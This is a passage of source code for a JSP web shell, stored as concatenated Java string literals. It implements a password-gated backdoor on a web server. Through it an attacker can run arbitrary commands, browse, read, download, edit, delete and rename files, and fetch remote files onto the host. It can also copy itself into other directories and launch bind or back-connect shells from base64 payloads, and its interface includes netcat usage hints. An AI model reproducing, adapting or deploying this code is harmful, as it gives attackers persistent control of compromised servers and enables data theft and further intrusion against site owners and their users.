"				// If parameter is dir, change saveInDir to dir\n" +
"				if (paramName.equals(\"dir\")) saveInDir = line;\n" +
"				line = getLine(is);\n" +
"				continue;\n" +
"			}\n" +
"			try {\n" +
"				OutputStream os = null;\n" +
"				String path = null;\n" +
"				if (saveFiles) os = new FileOutputStream(path = getFileName(saveInDir,\n" +
"						fileInfo.clientFileName));\n" +
"				else os = new ByteArrayOutputStream(ONE_MB);\n" +
"				boolean readingContent = true;\n" +
"				byte previousLine[] = new byte[2 * ONE_MB];\n" +
"				byte temp[] = null;\n" +
"				byte currentLine[] = new byte[2 * ONE_MB];\n" +
"				int read, read3;\n" +
"				if ((read = is.readLine(previousLine, 0, previousLine.length)) == -1) {\n" +
"					line = null;\n" +
"					break;\n" +
"				}\n" +
"				while (readingContent) {\n" +
"					if ((read3 = is.readLine(currentLine, 0, currentLine.length)) == -1) {\n" +
"						line = null;\n" +
"						break;\n" +
"					}\n" +
"					if (compareBoundary(boundary, currentLine)) {\n" +
"						os.write(previousLine, 0, read - 2);\n" +
"						line = new String(currentLine, 0, read3);\n" +
"						break;\n" +
"					}\n" +
"					else {\n" +
"						os.write(previousLine, 0, read);\n" +
"						temp = currentLine;\n" +
"						currentLine = previousLine;\n" +
"						previousLine = temp;\n" +
"						read = read3;\n" +
"					}//end else\n" +
"				}//end while\n" +
"				os.flush();\n" +
"				os.close();\n" +
"				if (!saveFiles) {\n" +
"					ByteArrayOutputStream baos = (ByteArrayOutputStream) os;\n" +
"					fileInfo.setFileContents(baos.toByteArray());\n" +
"				}\n" +
"				else fileInfo.file = new File(path);\n" +
"				dataTable.put(paramName, fileInfo);\n" +
"			}//end try\n" +
"			catch (IOException e) {\n" +
"				throw e;\n" +
"			}\n" +
"		}\n" +
"		return dataTable;\n" +
"	}\n" +
"\n" +
"	/**\n" +
"	 * Compares boundary string to byte array\n" +
"	 */\n" +
"	private boolean compareBoundary(String boundary, byte ba[]) {\n" +
"		if (boundary == null || ba == null) return false;\n" +
"		for (int i = 0; i < boundary.length(); i++)\n" +
"			if ((byte) boundary.charAt(i) != ba[i]) return false;\n" +
"		return true;\n" +
"	}\n" +
"\n" +
"	/** Convenience method to read HTTP header lines */\n" +
"	private synchronized String getLine(ServletInputStream sis) throws IOException {\n" +
"		byte b[] = new byte[1024];\n" +
"		int read = sis.readLine(b, 0, b.length), index;\n" +
"		String line = null;\n" +
"		if (read != -1) {\n" +
"			line = new String(b, 0, read);\n" +
"			if ((index = line.indexOf('\\n')) >= 0) line = line.substring(0, index - 1);\n" +
"		}\n" +
"		return line;\n" +
"	}\n" +
"\n" +
"	public String getFileName(String dir, String fileName) throws IllegalArgumentException {\n" +
"		String path = null;\n" +
"		if (dir == null || fileName == null) throw new IllegalArgumentException(\n" +
"				\"dir or fileName is null\");\n" +
"		int index = fileName.lastIndexOf('/');\n" +
"		String name = null;\n" +
"		if (index >= 0) name = fileName.substring(index + 1);\n" +
"		else name = fileName;\n" +
"		index = name.lastIndexOf('\\\\');\n" +
"		if (index >= 0) fileName = name.substring(index + 1);\n" +
"		path = dir + File.separator + fileName;\n" +
"		if (File.separatorChar == '/') return path.replace('\\\\', File.separatorChar);\n" +
"		else return path.replace('/', File.separatorChar);\n" +
"	}\n" +
"} //End of class HttpMultiPartParser\n" +
"\n" +
"Hashtable cookieTable(Cookie[] cookies) {\n" +
"	Hashtable cookieTable = new Hashtable();\n" +
"	if (cookies != null) {\n" +
"		for (int i=0; i < cookies.length; i++)\n" +
"			cookieTable.put(cookies[i].getName(), cookies[i].getValue());\n" +
"	}\n" +
"	return cookieTable;\n" +
"}\n" +
"\n" +
"%><%\n" +
"//################# INIT GOES HERE #######################==================================================]\n" +
"//String xCwd_ = getServletConfig().getServletContext().getRealPath(request.getRequestURI());\n" +
"String xCwd_ = getServletConfig().getServletContext().getRealPath(request.getRequestURI());\n" +
"String xCwd = xCwd_.substring(0,xCwd_.lastIndexOf(getSlash()));\n" +
"chdir(xCwd);\n" +
"\n" +
"String result = \"\";\n" +
"String check = \"\";\n" +
"Hashtable _COOKIE = cookieTable(request.getCookies());\n" +
"Cookie myCookie;\n" +
"boolean auth = false;\n" +
"if((request.getParameter(\"passw\")!=null) && (!request.getParameter(\"passw\").equals(\"\"))){\n" +
"	check = request.getParameter(\"passw\").trim();\n" +
"	if(check.equals(shell_password)){\n" +
"		myCookie = new Cookie(\"pass\",check);\n" +
"		myCookie.setMaxAge(3600*24*7);\n" +
"		response.addCookie(myCookie);\n" +
"	}\n" +
"	else {\n" +
"		myCookie = new Cookie(\"pass\",\"\");\n" +
"		myCookie.setMaxAge(0);\n" +
"		response.addCookie(myCookie);\n" +
"	}\n" +
"}\n" +
"if(_COOKIE.containsKey(\"pass\")) {\n" +
"	check = (String) _COOKIE.get(\"pass\");\n" +
"}\n" +
"\n" +
"if(check.equals(shell_password)){\n" +
"	auth = true;\n" +
"}\n" +
"else auth = false;\n" +
"\n" +
"\n" +
"if((request.getParameter(\"img\")!=null) && (!request.getParameter(\"img\").equals(\"\"))){\n" +
"	String myfile = request.getParameter(\"img\");\n" +
"	if(is_file(myfile)){\n" +
"		response.setContentType(\"image/png\");\n" +
"		OutputStream o = response.getOutputStream();\n" +
"		FileInputStream fis = new FileInputStream(myfile);\n" +
"		int i;\n" +
"		while ((i=fis.read()) != -1){ o.write(i); }\n" +
"		fis.close();\n" +
"		o.flush();\n" +
"		o.close();\n" +
"		return;\n" +
"	}\n" +
"	else{\n" +
"		String file = \"\";\n" +
"		if(myfile.equals(\"icon\")){\n" +
"			file = icon;\n" +
"		}\n" +
"		else if(myfile.equals(\"bg\")){\n" +
"			file = bg;\n" +
"		}\n" +
"		byte[] data = b64decode(file);\n" +
"		response.setContentType(\"image/png\");\n" +
"		OutputStream o = response.getOutputStream();\n" +
"        o.write(data);\n" +
"		o.flush();\n" +
"		o.close();\n" +
"		return;\n" +
"    }\n" +
"}\n" +
"if((request.getParameter(\"get\")!=null) && (!request.getParameter(\"get\").equals(\"\"))){\n" +
"	String myfile = request.getParameter(\"get\");\n" +
"	File myfile__ = new File(myfile);\n" +
"	response.setContentType(\"application/octet-stream\");\n" +
"	response.setHeader(\"Content-Disposition\",\"attachment; filename=\\\"\" + myfile__.getName() + \"\\\"\");\n" +
"	OutputStream o = response.getOutputStream();\n" +
"	FileInputStream fis = new FileInputStream(myfile);\n" +
"	int i;\n" +
"	while ((i=fis.read()) != -1){ o.write(i); }\n" +
"	fis.close();o.flush();o.close();\n" +
"	return;\n" +
"}\n" +
"\n" +
"\n" +
"if((request.getParameter(\"dir\")!=null) && (!request.getParameter(\"dir\").equals(\"\"))){\n" +
"	String newdir = xcleanpath(urldecode(request.getParameter(\"dir\").trim()));\n" +
"	if((request.getParameter(\"oldfilename\")!=null) && (!request.getParameter(\"oldfilename\").equals(\"\"))){\n" +
"		if((request.getParameter(\"properties\")!=null) && (!request.getParameter(\"properties\").equals(\"\"))){\n" +
"			newdir = xcleanpath(xparentfolder(request.getParameter(\"oldfilename\")));\n" +
"		}\n" +
"	}\n" +
"	if(is_dir(newdir)){\n" +
"		chdir(newdir);\n" +
"		xCwd = newdir;\n" +
"	}\n" +
"	else if(is_file(newdir)){\n" +
"		newdir = newdir.substring(0,newdir.lastIndexOf(getSlash()));\n" +
"		if(is_dir(newdir)){\n" +
"			chdir(newdir);\n" +
"			xCwd = newdir;\n" +
"		}\n" +
"	}\n" +
"\n" +
"	if((request.getParameter(\"foldername\")!=null) && (!request.getParameter(\"foldername\").equals(\"\"))){\n" +
"		File myFile = new File(xcleanpath(xCwd + request.getParameter(\"foldername\")));\n" +
"		if(!myFile.exists()) myFile.mkdir();\n" +
"	}\n" +
"	else if((request.getParameter(\"del\")!=null) && (!request.getParameter(\"del\").equals(\"\"))){\n" +
"		String fdel = request.getParameter(\"del\");\n" +
"		if(is_file(fdel)) new File(fdel).delete();\n" +
"		else if(is_dir(fdel)){\n" +
"			xrmdir(fdel);\n" +
"			xCwd = xcleanpath(newdir);\n" +
"		}\n" +
"	}\n" +
"	else if((request.getParameter(\"childname\")!=null) && (!request.getParameter(\"childname\").equals(\"\"))){\n" +
"		String childname = request.getParameter(\"childname\").trim();\n" +
"		String ortu = getServletConfig().getServletContext().getRealPath(request.getRequestURI());\n" +
"		String con = xfileopen(ortu);\n" +
"		xfilesave(xCwd+childname,con);\n" +
"	}\n" +
"}\n" +
"\n" +
"if((request.getParameter(\"btnConnect\")!=null) && (!request.getParameter(\"btnConnect\").equals(\"\"))){\n" +
"	if((request.getParameter(\"bportC\")!=null) && (is_numeric(request.getParameter(\"bportC\")))){\n" +
"		String port = request.getParameter(\"bportC\");\n" +
"		String base64 = \"\";\n" +
"		if(is_win()) base64 = wBind;\n" +
"		else base64 = xBack;\n" +
"		if(xrunexploit(xCwd,base64,port,request.getRemoteAddr())){\n" +
"		}\n" +
"	}\n" +
"}\n" +
"else if((request.getParameter(\"btnListen\")!=null) && (!request.getParameter(\"btnListen\").equals(\"\"))){\n" +
"	if((request.getParameter(\"lportC\")!=null) && (is_numeric(request.getParameter(\"lportC\")))){\n" +
"		String port = request.getParameter(\"lportC\");\n" +
"		String base64 = \"\";\n" +
"		if(is_win()) base64 = wBind;\n" +
"		else base64 = xBind;\n" +
"		if(xrunexploit(xCwd,base64,port,\"\")){\n" +
"		}\n" +
"	}\n" +
"}\n" +
"\n" +
"\n" +
"\n" +
"if ((request.getContentType() != null)\t&& (request.getContentType().toLowerCase().startsWith(\"multipart\"))) {\n" +
"	HttpMultiPartParser myParser = new HttpMultiPartParser();\n" +
"	try{\n" +
"		int bstart = request.getContentType().lastIndexOf(\"oundary=\");\n" +
"		String bound = request.getContentType().substring(bstart + 8);\n" +
"		int clength = request.getContentLength();\n" +
"		Hashtable ht = myParser.processData(request.getInputStream(), bound, xCwd, clength);\n" +
"		if(ht.get(\"btnNewUploadUrl\")!=null && !ht.get(\"btnNewUploadUrl\").equals(\"\")){\n" +
"			if(ht.get(\"fileurl\")!=null && !ht.get(\"fileurl\").equals(\"\")){\n" +
"				URL myUrl = new URL(ht.get(\"fileurl\").toString());\n" +
"				URLConnection myCon = myUrl.openConnection();\n" +
"				int conLength = myCon.getContentLength();\n" +
"				InputStream raw = myCon.getInputStream();\n" +
"				InputStream in = new BufferedInputStream(raw);\n" +
"				byte[] data = new byte[conLength];\n" +
"				int bytesRead = 0;\n" +
"				int offset = 0;\n" +
"				while(offset < conLength){\n" +
"					bytesRead = in.read(data, offset, data.length - offset);\n" +
"					if(bytesRead == -1) break;\n" +
"					offset += bytesRead;\n" +
"				}\n" +
"				in.close();\n" +
"				if(offset == conLength){\n" +
"					String fname = myUrl.getFile();\n" +
"					fname = fname.substring(fname.lastIndexOf('/')+1);\n" +
"					if(ht.get(\"filename\")!=null && !ht.get(\"filename\").equals(\"\")){\n" +
"						fname = ht.get(\"filename\").toString().trim();\n" +
"					}\n" +
"					FileOutputStream ooo = new FileOutputStream(xCwd + fname);\n" +
"					ooo.write(data);ooo.flush();ooo.close();\n" +
"				}\n" +
"			}\n" +
"		}\n" +
"		else if(ht.get(\"btnNewUploadLocal\")!=null && !ht.get(\"btnNewUploadLocal\").equals(\"\")){\n" +
"			FileInfo fi = (FileInfo) ht.get(\"filelocal\");\n" +
"			String clientFileName = xCwd + fi.clientFileName.trim();\n" +
"			if(ht.get(\"filename\")!=null && !ht.get(\"filename\").equals(\"\")){\n" +
"				String filename = xCwd + ht.get(\"filename\").toString().trim();\n" +
"				File clientFile = new File(clientFileName);\n" +
"				clientFile.renameTo(new File(filename));\n" +
"			}\n" +
"		}\n" +
"	}\n" +
"	catch(Exception e){  }\n" +
"}\n" +
"\n" +
"if((request.getParameter(\"cmd\")!=null) && (!request.getParameter(\"cmd\").equals(\"\"))){\n" +
"	String cmd = urldecode(request.getParameter(\"cmd\"));\n" +
"	String newdir = \"\";\n" +
"	if(cmd.toLowerCase().startsWith(\"cd \")){\n" +
"		newdir = cmd.substring(3).trim();\n" +
"		if(is_win()) newdir = newdir.replace(\"/\",\"\\\\\");\n" +
"		if(newdir.equals(\"\\\\\") && xCwd.length()>=3){ xCwd = xCwd.substring(0,3); }\n" +
"		else if(newdir.equals(\".\")) { }\n" +
"		else if(newdir.equals(\"..\")) {\n" +
"			xCwd = xcleanpath(xparentfolder(xCwd));\n" +
"		}\n" +
"		else{\n" +
"			if(newdir.indexOf(\":\") > 0){\n" +
"				if(is_dir(newdir)){\txCwd = xcleanpath(newdir); }\n" +
"			}\n" +
"			else if(is_dir(newdir)){\n" +
"				xCwd = xcleanpath(newdir);\n" +
"			}\n" +
"			else{\n" +
"				if(is_dir(xCwd + newdir)) { xCwd = xcleanpath(xCwd + newdir); }\n" +
"			}\n" +
"		}\n" +
"		result = xdir(xCwd);\n" +
"	}\n" +
"	else if(cmd.matches(\"^\\\\w{1}:.*\")){\n" +
"		if(is_dir(cmd)){ xCwd = xcleanpath(cmd); }\n" +
"		result = xdir(xCwd);\n" +
"	}\n" +
"	else {\n" +
"		String result_ = htmlspecialchars(ekse(cmd,xCwd));\n" +
"		if(!result_.equals(\"\")) result = result_.replace(\"\\n\",\"<br />\");\n" +
"		else {\n" +
"			result = xdir(xCwd);\n" +
"		}\n" +
"	}\n" +
"	chdir(xCwd);\n" +
"}\n" +
"else if((request.getParameter(\"properties\")!=null) && (!request.getParameter(\"properties\").equals(\"\"))){\n" +
"	String fname = xcleanpath(urldecode(request.getParameter(\"properties\")));\n" +
"	String oldname = \"\";\n" +
"	if((request.getParameter(\"oldfilename\")!=null) && (!request.getParameter(\"oldfilename\").equals(\"\"))){\n" +
"		oldname = request.getParameter(\"oldfilename\");\n" +
"		File oldfile = new File(oldname);\n" +
"		oldfile.renameTo(new File(fname));\n" +
"	}\n" +
"	String dir = xCwd;\n" +
"	String fcont = \"\";\n" +
"	String fview = \"\";\n" +
"	String fsize = \"\";\n" +
"	String faction = \"\";\n" +
"	String type = \"\";\n" +
"	if(is_dir(fname)){\n" +
"		fsize = \"DIR\";\n" +
"		fcont = xdir(fname);\n" +
"		faction = \"<a href=\\\"?dir=\" + xcleanpath(fname) + \"&properties=\" + xcleanpath(fname) + \"\\\">Properties</a> | <a href=\\\"?dir=\" + xcleanpath(xparentfolder(fname)) + \"&del=\" + xcleanpath(fname) + \"\\\">Remove</a>\";\n" +
"	}\n" +
"	else{\n" +
"		fsize = xparsefilesize(xfilesize(fname)) + \" <span class=\\\"gaul\\\">( </span>\" + xfilesize(fname) + \" bytes<span class=\\\"gaul\\\"> )</span>\";\n" +
"		if((request.getParameter(\"type\")!=null) && (!request.getParameter(\"type\").equals(\"\"))) type = request.getParameter(\"type\").trim();\n" +
"		else{\n" +
"			if(is_image(fname)) type = \"img\";\n" +
"			else type = \"text\";\n" +
"		}\n" +
"		if(type.equals(\"img\")){\n" +
"			String imglink = \"<p><a href=\\\"?img=\" + fname + \"\\\" target=\\\"_blank\\\"><span class=\\\"gaul\\\">[ </span>view full size<span class=\\\"gaul\\\"> ]</span></a></p>\";\n" +
"			fcont = \"<div style=\\\"text-align:center;width:100%;\\\">\" + imglink + \"<img width=\\\"800\\\" src=\\\"?img=\" + fname + \"\\\" alt=\\\"\\\" style=\\\"margin:8px auto;padding:0;border:0;\\\" /></div>\";\n" +
"		}\n" +
"		else{\n" +
"			String code = htmlspecialchars(xfileopen(fname));\n" +
"			fcont = \"<div class=\\\"boxcode\\\">\" + code.replace(\"\\n\",\"<br />\") + \"</div>\";\n" +
"		}\n" +
"\n" +
"		faction = \"<a href=\\\"?dir=\" + xcleanpath(dir) + \"&view=\" + fname + \"\\\">Edit</a> | <a href=\\\"?get=\" + fname + \"\\\">Download</a> | <a href=\\\"?dir=\" + xcleanpath(dir) + \"&del=\" + fname + \"\\\">Remove</a>\";\n" +
"		fview = \"<a href=\\\"?dir=\" + xcleanpath(dir) + \"&properties=\" + fname + \"&type=text\\\"><span class=\\\"gaul\\\">[ </span>text<span class=\\\"gaul\\\"> ]</span></a><a href=\\\"?dir=\" + xcleanpath(dir) + \"&properties=\" + fname + \"&type=img\\\"><span class=\\\"gaul\\\">[ </span>image<span class=\\\"gaul\\\"> ]</span></a>\";\n" +
"	}\n" +
"	String fperm = xfileperms(fname);\n" +
"	String filemtime = xfilelastmodified(fname);\n" +
"	result = \"<div style=\\\"display:inline;\\\">\" +\n" +
"	\"<form action=\\\"?\\\" method=\\\"get\\\" style=\\\"margin:0;padding:1px 8px;text-align:left;\\\">\" +\n" +
"	\"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + dir + \"\\\" />\" +\n" +
"	\"<input type=\\\"hidden\\\" name=\\\"oldfilename\\\" value=\\\"\" + fname + \"\\\" />\" + faction + \" | \" +\n" +
"	\"<span><input style=\\\"width:50%;\\\" type=\\\"text\\\" name=\\\"properties\\\" value=\\\"\" + fname + \"\\\" />\" +\n" +
"	\"&nbsp;<input style=\\\"width:120px\\\" class=\\\"btn\\\" type=\\\"submit\\\" name=\\\"btnRename\\\" value=\\\"Rename\\\" />\" +\n" +
"	\"</span>\" +\n" +
"	\"<div class=\\\"fprop\\\">\" +\n" +
"	\"Size = \" + fsize + \"<br />\" +\n" +
"	\"Permission = <span class=\\\"gaul\\\">( </span>\" + fperm + \"<span class=\\\"gaul\\\"> )</span><br />\" +\n" +
"	\"Last Modified = <span class=\\\"gaul\\\">( </span>\" + filemtime + \"<span class=\\\"gaul\\\"> )</span><br />\" +\n" +
"	fview + \"</div>\" + fcont + \"</form></div>\";\n" +
"}\n" +
"else if(((request.getParameter(\"view\")!=null) && (!request.getParameter(\"view\").equals(\"\"))) || ((request.getParameter(\"filename\")!=null) && (!request.getParameter(\"filename\").equals(\"\")))){\n" +
"	String mymsg = \"\";\n" +
"	String pesan = \"\";\n" +
"	String fpath = \"\";\n" +
"	boolean dos = false;\n" +
"	if((request.getParameter(\"save\")!=null) && (!request.getParameter(\"save\").equals(\"\"))){\n" +
"		if((request.getParameter(\"dos\")!=null) && (request.getParameter(\"dos\").equals(\"true\"))){ dos = true; }\n" +
"		String saveas = request.getParameter(\"saveas\");\n" +
"		BufferedWriter outs = new BufferedWriter(new FileWriter(saveas));\n" +
"		StringReader text = new StringReader(request.getParameter(\"filesource\"));\n" +
"		int i;\n" +
"		boolean cr = false;\n" +
"		String lineend = \"\\n\";\n" +
"		if (dos) lineend = \"\\r\\n\";\n" +
"		while ((i = text.read()) >= 0) {\n" +
"			if (i == '\\r') cr = true;\n" +
"			else if (i == '\\n') {\n" +
"				outs.write(lineend);\n" +
"				cr = false;\n" +
"			}\n" +
"			else if (cr) {\n" +
"				outs.write(lineend);\n" +
"				cr = false;\n" +
"			}\n" +
"			else {\n" +
"				outs.write(i);\n" +
"				cr = false;\n" +
"			}\n" +
"		}\n" +
"		outs.flush();\n" +
"		outs.close();\n" +
"\n" +
"		if(is_file(saveas)) pesan = \"File Saved\";\n" +
"		else pesan = \"Failed to save file\";\n" +
"		mymsg = \"<span style=\\\"float:right;\\\"><span class=\\\"gaul\\\">[ </span>\" + pesan + \"<span class=\\\"gaul\\\"> ]</span></span>\";\n" +
"	}\n" +
"	if((request.getParameter(\"view\")!=null) && (!request.getParameter(\"view\").equals(\"\"))) {\n" +
"		fpath = request.getParameter(\"view\");\n" +
"		if((request.getParameter(\"saveas\")!=null) && (!request.getParameter(\"saveas\").equals(\"\"))){\n" +
"			fpath = request.getParameter(\"saveas\");\n" +
"		}\n" +
"	}\n" +
"	else fpath = xCwd + request.getParameter(\"filename\");\n" +
"\n" +
"	StringBuffer result_ = new StringBuffer(\"\");;\n" +
"	BufferedReader reader = new BufferedReader(new FileReader(fpath));\n" +
"	int i;\n" +
"\n" +
"	boolean cr = false;\n" +
"	while ((i = reader.read()) >= 0) {\n" +
"		result_.append((char) i);\n" +
"		if (i == '\\r') cr = true;\n" +
"		else if (cr && (i == '\\n')) dos = true;\n" +
"		else cr = false;\n" +
"	}\n" +
"	reader.close();\n" +
"	String doz = \"\";if(dos) doz=\"true\";else doz=\"false\";\n" +
"	result = \"<p style=\\\"padding:0;margin:0;text-align:left;\\\"><a href=\\\"?dir=\" + xCwd + \"&properties=\" + fpath + \"\\\">\" + xfilesummary(fpath) + \"</a>\" + mymsg + \"</p><div style=\\\"clear:both;margin:0;padding:0;\\\"></div>\" +\n" +
"	\"<form action=\\\"?dir=\" + xCwd + \"&view=\" + fpath + \"\\\" method=\\\"post\\\">\" +\n" +
"	\"<textarea name=\\\"filesource\\\" style=\\\"width:100%;height:200px;\\\">\" + result_ + \"</textarea>\" +\n" +
"	\"<input type=\\\"text\\\" style=\\\"width:80%;\\\"  name=\\\"saveas\\\" value=\\\"\" + fpath + \"\\\" />\" +\n" +
"	\"<input type=\\\"hidden\\\" style=\\\"width:80%;\\\"  name=\\\"dos\\\" value=\\\"\" + doz + \"\\\" />\" +\n" +
"	\"&nbsp;<input type=\\\"submit\\\" class=\\\"btn\\\" style=\\\"width:120px;\\\" name=\\\"save\\\" value=\\\"Save As\\\" />\" +\n" +
"	\"</form>\";\n" +
"}\n" +
"else{\n" +
"	result = xdir(xCwd);\n" +
"}\n" +
"//################# Finalizing #######################======================================================]\n" +
"File xcfile = new File(\".\");\n" +
"xCwd = xcfile.getCanonicalPath();\n" +
"String html_title = \"\";\n" +
"String html_head = \"\";\n" +
"String html_body = \"\";\n" +
"if(auth){\n" +
"	String bportC = \"\";\n" +
"	String lportC = \"\";\n" +
"	if(request.getParameter(\"bportC\")!=null) bportC = request.getParameter(\"bportC\");\n" +
"	else bportC = shell_fav_port;\n" +
"	if(request.getParameter(\"lportC\")!=null) lportC = request.getParameter(\"lportC\");\n" +
"	else lportC = shell_fav_port;\n" +
"\n" +
"	html_title = shell_title + \" \" + xCwd;\n" +
"	html_head = \"<title>\" + html_title + \"</title>\" +\n" +
"<link rel=\\\"SHORTCUT ICON\\\" href=\\\"\" + script_name + \"?img=icon\\\" />\" + shell_style +\n" +
"<script type=\\\"text/javascript\\\">\" +\n" +
"function updateInfo(boxid,typ){\" +\n" +
"	if(typ == 0){\" +\n" +
"		var pola = 'example: (using netcat) run &quot;nc -l -p __PORT__&quot; and then press Connect';\t\" +\n" +
"	}\" +\n" +
"	else{\" +\n" +
"		var pola = 'example: (using netcat) press &quot;Listen&quot; and then run &quot;nc \" + xServerIP + \" __PORT__&quot;;\t\" +\n" +
"	}\" +\n" +
"	var portnum = document.getElementById(boxid).value;\" +\n" +
"	var hasil = pola.replace('__PORT__', portnum);\" +\n" +
"	document.getElementById(boxid+'_').innerHTML = hasil;\" +\n" +
"}\" +\n" +
"function show(boxid){\" +\n" +
"	var box = document.getElementById(boxid);\" +\n" +
"	if(box.style.display != 'inline'){\" +\n" +
"		document.getElementById('newfile').style.display = 'none';\" +\n" +
"		document.getElementById('newfolder').style.display = 'none';\" +\n" +
"		document.getElementById('newupload').style.display = 'none';\" +\n" +
"		document.getElementById('newchild').style.display = 'none';\" +\n" +
"		document.getElementById('newconnect').style.display = 'none';\" +\n" +
"		box.style.display = 'inline';\" +\n" +
"		box.focus();\" +\n" +
"	}\" +\n" +
"	else box.style.display = 'none';\" +\n" +
"}\" +\n" +
"function highlighthexdump(address){\" +\n" +
"	var target = document.getElementById(address);\" +\n" +
"	target.style.background = '\" + shell_color + \"';\" +\n" +
"}\" +\n" +
"function unhighlighthexdump(address){\" +\n" +
"	var target = document.getElementById(address);\" +\n" +
"	target.style.background = 'none';\" +\n" +
"}\" +\n" +
"</script>\";\n" +
"html_body = \"<div id=\\\"wrapper\\\">\" +\n" +
"<h1 onmouseover=\\\"this.style.cursor='pointer';this.style.cursor='hand';\\\"  onclick=\\\"window.location= '?';\\\"><a href=\\\"?\\\">\" + shell_title + \"</a></h1>\" +\n" +
"<div class=\\\"box\\\">\" + xHeader +\n" +
"<div class=\\\"fpath\\\">\" + xdrive() + xparsedir(xCwd) +\n" +
"</div>\" +\n" +
"<div class=\\\"menu\\\">\" +\n" +
"<a href=\\\"javascript:show('newfile');\\\"><span class=\\\"gaul\\\">[ </span> New File<span class=\\\"gaul\\\"> ]</span></a>&nbsp;\" +\n" +
"<a href=\\\"javascript:show('newfolder');\\\"><span class=\\\"gaul\\\">[ </span>New Folder<span class=\\\"gaul\\\"> ]</span></a>&nbsp;\" +\n" +
"<a href=\\\"javascript:show('newchild');\\\"><span class=\\\"gaul\\\">[ </span>Replicate<span class=\\\"gaul\\\"> ]</span></a>&nbsp;\" +\n" +
"<a href=\\\"javascript:show('newupload');\\\"><span class=\\\"gaul\\\">[ </span>Upload<span class=\\\"gaul\\\"> ]</span></a>&nbsp;\" +\n" +
"<a href=\\\"javascript:show('newconnect');\\\"><span class=\\\"gaul\\\">[ </span>BindShell<span class=\\\"gaul\\\"> ]</span></a>&nbsp;\" +\n" +
"</div>\" +\n" +
"<div class=\\\"hidden\\\" id=\\\"newconnect\\\">\" +\n" +
"<form method=\\\"get\\\" action=\\\"?\\\" style=\\\"display:inline;margin:0;padding:0;\\\">\" +\n" +
"<table class=\\\"tblBox\\\" style=\\\"width:100%;\\\">\" +\n" +
"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + xCwd + \"\\\" />\" +\n" +
"<tr><td style=\\\"width:130px;\\\">BackConnect</td><td style=\\\"width:200px;\\\">\" +\n" +
"Port&nbsp;<input maxlength=\\\"5\\\" id=\\\"backC\\\" onkeyup=\\\"updateInfo('backC',0);\\\" style=\\\"width:60px;\\\" type=\\\"text\\\" name=\\\"bportC\\\" value=\\\"\" + bportC + \"\\\" />\" +\n" +
"&nbsp;<input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnConnect\\\" value=\\\"Connect\\\" />\" +\n" +
"</td>\" +\n" +
"<td><span id=\\\"backC_\\\" class=\\\"msgcon\\\">example: (using netcat) run &quot;nc -l -p \" + bportC + \"&quot; and then press Connect</span></td>\" +\n" +
"</tr>\" +\n" +
"<tr><td>Listen</td><td>\" +\n" +
"Port&nbsp;<input maxlength=\\\"5\\\" id=\\\"listenC\\\" onkeyup=\\\"updateInfo('listenC',1);\\\" style=\\\"width:60px;\\\" type=\\\"text\\\" name=\\\"lportC\\\" value=\\\"\" + lportC + \"\\\" />\" +\n" +
"&nbsp;<input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnListen\\\" value=\\\"Listen\\\" />\" +\n" +
"</td>\" +\n" +
"<td><span id=\\\"listenC_\\\" class=\\\"msgcon\\\">example: (using netcat) press &quot;Listen&quot; and then run &quot;nc \" + xServerIP + \" \" + lportC + \"&quot;</span></td>\" +\n" +
"</tr></table></form></div>\" +\n" +
"<div class=\\\"hidden\\\" id=\\\"newfolder\\\">\" +\n" +
"<form method=\\\"get\\\" action=\\\"?\\\" style=\\\"display:inline;margin:0;padding:0;\\\">\" +\n" +
"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + xCwd + \"\\\" />\" +\n" +
"<table class=\\\"tblBox\\\" style=\\\"width:560px;\\\">\" +\n" +
"<tr><td style=\\\"width:120px;\\\">New Foldername</td><td style=\\\"width:304px;\\\">\" +\n" +
"<input style=\\\"width:300px;\\\" type=\\\"text\\\" name=\\\"foldername\\\" value=\\\"newfolder\\\" />\" +\n" +
"</td><td>\" +\n" +
"<input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnNewfolder\\\" value=\\\"Create\\\" />\" +\n" +
"</td></tr></table></form></div>\" +\n" +
"<div class=\\\"hidden\\\" id=\\\"newfile\\\">\" +\n" +
"<form action=\\\"?\\\" method=\\\"get\\\" style=\\\"display:inline;margin:0;padding:0;\\\">\" +\n" +
"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + xCwd + \"\\\" />\" +\n" +
"<table class=\\\"tblBox\\\" style=\\\"width:560px;\\\">\" +\n" +
"<tr><td style=\\\"width:120px;\\\">New Filename</td><td style=\\\"width:304px;\\\">\" +\n" +
"<input style=\\\"width:300px;\\\" type=\\\"text\\\" name=\\\"filename\\\" value=\\\"newfile\\\" />\" +\n" +
"</td><td>\" +\n" +
"<input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnNewfile\\\" value=\\\"Create\\\" />\" +\n" +
"</td></tr></form></table></div>\" +\n" +
"<div class=\\\"hidden\\\" id=\\\"newupload\\\">\" +\n" +
"<form method=\\\"post\\\" action=\\\"?dir=\" + xCwd + \"\\\" enctype=\\\"multipart/form-data\\\" style=\\\"display:inline;margin:0;padding:0;\\\">\" +\n" +
"<table class=\\\"tblBox\\\" style=\\\"width:560px;\\\">\" +\n" +
"<tr><td style=\\\"width:120px;\\\">Save as</td><td><input style=\\\"width:300px;\\\" type=\\\"text\\\" name=\\\"filename\\\" value=\\\"\\\" /></td></tr>\" +\n" +
"<tr><td style=\\\"width:120px;\\\">From Url</td><td style=\\\"width:304px;\\\">\" +\n" +
"<input style=\\\"width:300px;\\\" type=\\\"text\\\" name=\\\"fileurl\\\" value=\\\"\\\" />\" +\n" +
"</td><td><input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnNewUploadUrl\\\" value=\\\"Get\\\" /></td></tr>\" +\n" +
"<tr><td style=\\\"width:120px;\\\">From Computer</td><td style=\\\"width:304px;\\\">\" +\n" +
"<input style=\\\"width:300px;\\\" type=\\\"file\\\" name=\\\"filelocal\\\" />\" +\n" +
"</td><td><input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnNewUploadLocal\\\" value=\\\"Get\\\" />\" +\n" +
"</td></tr></table></form></div>\" +\n" +
"<div class=\\\"hidden\\\" id=\\\"newchild\\\">\" +\n" +
